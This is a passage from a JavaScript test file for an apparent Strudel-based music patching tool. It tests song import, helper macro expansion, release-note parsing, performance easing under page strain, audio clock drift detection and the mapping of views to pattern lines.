  sound("brown*2").gain(0.4),
  chordSynth( "<{0 3 5 2} {0 1 3 5 2 1} {0 1 <3!3 5b> 2} {0 1 3 1 2}>").pan(0).gain(0.3).color('red'),
  withBass ? bassSynth("<-7(4,8)>", {scale: scales.bass, sound: "gm_synth_bass_2", release: 0.1}).gain(2).color('cyan')
  ._punchcard({ width: 1800, height: 100}) 
  : [],
)

arrange(
  [16, intro.when(true, x => x.theme("strudelTheme"))],
  [16, part1({ withBass: true }).when(true, x => x.theme("githubDark"))],
  [9999, silence.when(true, x => x.theme("strudelTheme"))]
)
.fontFamily("x3270")
`;
  const r = importStrudel(song), t = r.graph ? r.graph.nodes.map((n) => n.type) : [];
  check('Import (a real song, Strudeldudel): the helpers are written out, nothing is skipped, and the arrangement, both parts, the bass and its punchcard are modules', !r.error && r.report.skipped.length === 0 && t.includes('arrange') && t.includes('punchcard') && t.filter((x) => x === 'stack').length >= 2 && r.report.notes.some((x) => /chordSynth: a helper/.test(x)), [r.error, r.report.skipped.map((x) => x.reason), t]);
  const out = r.graph ? compile(r.graph).code : '';
  // what the song itself plays: its own functions run by Strudel, with the calls that only draw (theme, fontFamily, punchcard) taken out
  const plain = song.replace(/\.when\(true, x => x\.theme\("[^"]*"\)\)/g, '').replace(/\.fontFamily\("[^"]*"\)/, '').replace(/\._punchcard\(\{[^}]*\}\)/, '');
  const evs = async (c) => (await evaluate(c, false)).queryArc(0, 36).filter((h) => h.hasOnset()).map((h) => { const v = { ...h.value }; delete v.color; return `${h.whole.begin.toFraction()} ${JSON.stringify(Object.fromEntries(Object.entries(v).sort()))}`; }).sort().join('\n');
  let a = '', b = '', err = null;
  try { a = await evs(plain); b = await evs(out); } catch (e) { err = String(e).slice(0, 200); }
  check('Import (a real song, Strudeldudel): the board plays what the song plays over 36 cycles (every event and control; the silence at the end too)', !err && a.length > 0 && a === b, [err, a.split('\n').length, b.split('\n').length]);
}

// Helpers with settings (D139): each shape on its own
{
  const { expandMacros } = await import('../src/macros.js'), { importStrudel } = await import('../src/importer.js');
  const events = async (c) => (await evaluate(c, false)).queryArc(0, 4).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()} ${JSON.stringify(Object.fromEntries(Object.entries(h.value).sort()))}`).sort().join('|');
  const same = async (name, song) => { const r = importStrudel(song); const back = r.graph ? compile(r.graph).code : ''; check(`Helpers with settings: ${name} (imports with nothing skipped, plays the same events over 4 cycles)`, !r.error && r.report.skipped.length === 0 && (await events(song)) === (await events(back)) && (await events(back)).length > 0, [r.error, r.report?.skipped.map((x) => x.reason), back]); };
  await same('a default argument', 'let f = (a, wave = "sawtooth") => note(a).s(wave)\n$: f("c3 e3")\n$: f("c2", "square")');
  await same('options with ?? and a default', 'let g = (pat, o = {}) => pat.lpf(o.cut ?? 800).gain(o.vol ?? 0.7)\n$: g(s("bd"), { cut: 300 })\n$: g(s("sd*2"))');
  await same('a destructured settings object', 'let h = (pat, { cut = 500, q = 2 } = {}) => pat.lpf(cut).lpq(q)\n$: h(s("bd*2"), { q: 5 })');
  await same('a flag fixed where it is called', 'let part = ({ bass = true }) => stack(s("bd*2"), bass ? s("hh*4").gain(0.5) : s("sd"))\n$: part({ bass: false })\n$: part({ bass: true })');
  await same('a list of plain values the song defines', 'let scales = { a: "C:major", b: "D:minor" }\n$: n("0 2 4").scale(scales.a).s("sine")\n$: n("0 1").scale(scales.b).s("sine")');
  await same('.when(true, ...) is the call it applies', '$: s("bd*2").when(true, x => x.gain(0.4))');
  const nf = expandMacros('let g = (pat, o = {}) => pat.lpf(o.cut ?? 800)\nlet cut = 5\n$: g(s("bd"), { cut: cut })');
  check('Helpers with settings: a setting that is not written out where the helper is called leaves the helper as it is, with the reason', !/lpf\(800\)/.test(nf.code) && /not fixed/.test(nf.why.get('g') || ''), [...nf.why]);
  const im = importStrudel('$: s("bd").theme("x").fontFamily("y")');
  check('Import: theme() and fontFamily() are dropped with a note, not counted as skipped code', im.report.skipped.length === 0 && im.report.notes.filter((x) => /strudel\.cc draws its editor/.test(x)).length === 2, [im.report.skipped.map((x) => x.reason), im.report.notes]);
  const sil = importStrudel('arrange([2, s("bd*2")], [4, silence])'), sc = sil.graph ? compile(sil.graph).code : '';
  check('Import: a silence section in arrange() keeps its cycles as a rest', sil.report.skipped.length === 0 && /\[4, s\("~"\)/.test(sc) && (await events(sc)) === (await events('arrange([2, s("bd*2")], [4, silence])')), sc);
}

// Easing the drawing when the page is struggling (D140)
{
  { // Release notes (docs/RELEASES.md)
    const { parseReleases, stamp } = await import('../src/releases.js'), fsx = await import('node:fs');
    const real = parseReleases(fsx.readFileSync(new URL('../docs/RELEASES.md', import.meta.url), 'utf8'));
    check('Release notes: docs/RELEASES.md is well formed' + (real.problems.length ? ' [' + real.problems.join('; ') + ']' : ''), real.problems.length === 0 && !!real.latest);
    const sample = '# R\n\n## Unreleased\n\n- New: a\n- Fixed: b\n\n## r2 · 2026-01-02\n\nIntro line.\n\n- Note: c\n\n## r1 · 2026-01-01\n\n- New: d\n', p = parseReleases(sample);
    check('Release notes: unreleased and released entries, their kinds and intro line are read', p.problems.length === 0 && p.unreleased.items.length === 2 && p.latest.id === 'r2' && p.latest.intro === 'Intro line.' && p.releases.length === 3);
    const st = stamp(sample, '2026-02-03');
    check('Release notes: stamping turns Unreleased into the next release and opens an empty Unreleased', st.id === 'r3' && parseReleases(st.text).unreleased.items.length === 0 && parseReleases(st.text).latest.id === 'r3' && parseReleases(st.text).latest.items.length === 2 && parseReleases(st.text).problems.length === 0);
    let refused = ''; try { stamp('## Unreleased\n\n## r1 · 2026-01-01\n\n- New: d\n', '2026-02-03'); } catch (e) { refused = e.message; }
    check('Release notes: nothing is stamped when Unreleased is empty', /empty/.test(refused));
    check('Release notes: a bad bullet, a bad heading, a missing Unreleased and a release out of order are all reported', parseReleases('## Unreleased\n\n- Added: x\n').problems.length === 1 && parseReleases('## Whatever\n').problems.length >= 1 && parseReleases('## r1 · 2026-01-01\n\n- New: a\n').problems.length === 1 && parseReleases('## Unreleased\n\n## r3 · 2026-01-01\n\n- New: a\n\n## r1 · 2026-01-01\n\n- New: a\n').problems.length === 1);
  }
  const { createStrain, STEPS, DOTS, UP_EVERY_MS, CALM_MS } = await import('../src/strain.js');
  let t = 1_000_000; const seen = [], s = createStrain({ now: () => t, onChange: (l) => seen.push(l) });
  check('Strain: starts at step 0 and draws every frame with all cable dots', s.level === 0 && [0, 1, 2, 3].every((f) => s.draws(f)) && s.maxDots() === DOTS[0]);
  s.trouble(); check('Strain: trouble moves it up one step: every 2nd frame and fewer dots', s.level === 1 && s.draws(0) && !s.draws(1) && s.draws(2) && s.maxDots() === DOTS[1]);
  t += 1000; s.trouble(); check('Strain: more trouble within 8 seconds does not move it again (the step has to get time to help)', s.level === 1);
  t += UP_EVERY_MS; s.trouble(); check('Strain: after 8 seconds more trouble moves it to step 2: every 4th frame and no cable dots', s.level === 2 && s.draws(4) && !s.draws(6) && s.maxDots() === 0 && STEPS[2] === 4);
  check('Strain: step 2 still draws', !s.still);
  t += UP_EVERY_MS; s.trouble(); check('Strain: step 3 switches the live drawing off', s.level === 3 && s.still && s.maxDots() === 0 && s.easedTimes === 3);
  t += UP_EVERY_MS; s.trouble(); check('Strain: step 3 is the last step', s.level === 3 && s.easedTimes === 3);
  t += CALM_MS - 1000; s.tick(); check('Strain: it does not speed up before a calm minute and a half', s.level === 3);
  t += 2000; s.tick(); check('Strain: after a calm minute and a half it speeds up one step', s.level === 2 && !s.still);
  t += 5000; s.tick(); check('Strain: and waits another calm stretch before the next step', s.level === 2);
  t += CALM_MS; s.tick(); t += CALM_MS; s.tick(); check('Strain: back to step 0 after more calm stretches; every change was reported', s.level === 0 && seen.join() === '1,2,3,2,1,0');
  const keep = s.level; s.trouble(); s.reset(); check('Strain: reset goes straight back to step 0', keep === 0 && s.level === 0);
  // lighter sound (D145)
  const { createLight, LIGHT } = await import('../src/strain.js');
  let lt = 5_000_000; const lseen = []; const L = createLight({ now: () => lt, onChange: (v) => lseen.push(v) });
  L.trouble(false); lt += 1000; L.trouble(false); lt += 1000; L.trouble(false);
  check('Light: underruns while the drawing can still ease do not lighten the sound', !L.on);
  lt += 1000; L.trouble(true); check('Light: three underruns in 30 seconds with the drawing already off lighten the sound', L.on && lseen.join() === 'true');
  lt += LIGHT.CALM_MS - 1000; L.tick(); check('Light: it stays on until a calm stretch has passed', L.on);
  lt += 2000; L.tick(); check('Light: back to normal after the calm stretch', !L.on && lseen.join() === 'true,false');
  lt += 60000; L.trouble(true); lt += 40000; L.trouble(true); lt += 40000; L.trouble(true);
  check('Light: underruns spread over more than 30 seconds do not count together', !L.on);
  // the audio clock watcher (D144)
  const { createDrift, DRIFT } = await import('../src/strain.js');
  const d = createDrift(); let pm = 0, au = 0; const step = (ms, rate, playing = true) => { pm += ms; au += (ms / 1000) * rate; return d.sample(au, pm, playing); };
  let any = false; for (let i = 0; i < 40; i++) any = step(500, 1) || any;
  check('Drift: a steady audio clock never warns', !any);
  pm = 0; au = 0; const d2 = createDrift(); const sm = (ms, r, pl = true) => { pm += ms; au += (ms / 1000) * r; return d2.sample(au, pm, pl); };
  let early = false; for (let i = 0; i < 12; i++) early = sm(500, 0.9) || early;
  check('Drift: a slipping clock is not judged during the first seconds after play starts', !early || pm > DRIFT.SETTLE_MS);
  let hit = false; for (let i = 0; i < 20; i++) hit = sm(500, 0.95) || hit;
  check('Drift: a clock running at 0.95 warns once the settle time has passed', hit);
  let slight = false; const d3 = createDrift(); pm = 0; au = 0; const s3 = (ms, r) => { pm += ms; au += (ms / 1000) * r; return d3.sample(au, pm, true); };
  for (let i = 0; i < 60; i++) slight = s3(500, 0.996) || slight;
  check('Drift: 0.996 (normal timing noise) does not warn', !slight);
  check('Drift: stopping forgets the window', d3.sample(au, pm, false) === false && d3.sample(au + 1, pm + 100, true) === false);
}

// A view asks only the $: lines it belongs to (D142)
{
  const { linesFor } = await import('../src/views.js');
  const N = (id, type, params = {}) => ({ id, type, x: 0, y: 0, params });
  const W = (i, from, to, port = 'in') => ({ id: 'w' + i, from: { node: from, port: 'out' }, to: { node: to, port } });
  // two lines into one Output: a drum line ending in a Punchcard, and a bass line ending in a Scope
  const g = { v: 1, nodes: [N('d', 'sample', { name: 'bd*2' }), N('pc', 'punchcard'), N('b', 'sample', { name: 'sd*4' }), N('sc', 'scope', { style: 'wave' }), N('o', 'output', { bpm: 120, beats: 4 })],
    wires: [W(1, 'd', 'pc'), W(2, 'b', 'sc'), W(3, 'pc', 'o'), W(4, 'sc', 'o')] };
  const { code, segments } = compile(g);
  check('Views: the code has the two $: lines the board has', (code.match(/^\$:/gm) || []).length === 2);
  check('Views: a punchcard belongs to the line it is written in, a scope to the other', JSON.stringify(linesFor(g, 'pc', segments, 2)) === '[0]' && JSON.stringify(linesFor(g, 'sc', segments, 2)) === '[1]');
  check('Views: a count of lines that does not match what Strudel registered means ask the whole song (null)', linesFor(g, 'pc', segments, 3) === null && linesFor(g, 'pc', [], 0) === null);
  const gm = { ...g, nodes: g.nodes.map((n) => (n.id === 'd' ? { ...n, muted: true } : n)) }, cm = compile(gm);
  check('Views: a muted line, which is written as a comment, is not counted as one of the lines', (cm.code.match(/^\$:/gm) || []).length === 1 && JSON.stringify(linesFor(gm, 'sc', cm.segments, 1)) === '[0]');
  // the real engine: each $: line's own pattern, taken the way the engine takes it (a p() that notes `this`, put in place right before each evaluation), plays exactly what the whole song plays
  const { repl: mkRepl, Pattern } = await import('@strudel/core');
  let lines = [];
  const r2 = mkRepl({ defaultOutput() {}, getTime: () => 0, transpiler, setInterval, clearInterval, onEvalError: (e) => { throw e; },
    beforeEval: () => { lines = []; const orig = Pattern.prototype.p; Pattern.prototype.p = function (id) { lines.push(this); return orig.call(this, id); }; } });
  const song = 'setcpm(120/4)\n$: s("bd*2 sd?")\n$: n("0 2 4").s("sawtooth").sometimes(x=>x.add(note(12)))\n$: stack(s("hh*8"), s("cp(3,8)"))\n';
  await r2.evaluate(song, false);
  const key = (h) => h.whole.begin.toFraction() + '|' + h.whole.end.toFraction() + '|' + JSON.stringify(Object.fromEntries(Object.entries(h.value).filter(([k]) => k !== 'id').sort()));
  let same = lines.length === 3;
  for (const [a, z] of [[0, 1], [3, 4], [7.25, 7.5], [40, 42]]) {
    const whole = r2.state.pattern.queryArc(a, z).map(key).sort(), parts = lines.flatMap((p) => p.queryArc(a, z)).map(key).sort();
    if (JSON.stringify(whole) !== JSON.stringify(parts) || !whole.length) same = false;
  }
  check('Views: the lines the engine keeps are one per $: line, and together play exactly what the whole song plays (random parts too)', same, [lines.length]);
  await r2.evaluate('setcpm(120/4)\n$: s("bd")\n', false);
  check('Views: a new evaluation starts the list again', lines.length === 1);
}

process.exit(failures ? 1 : 0);
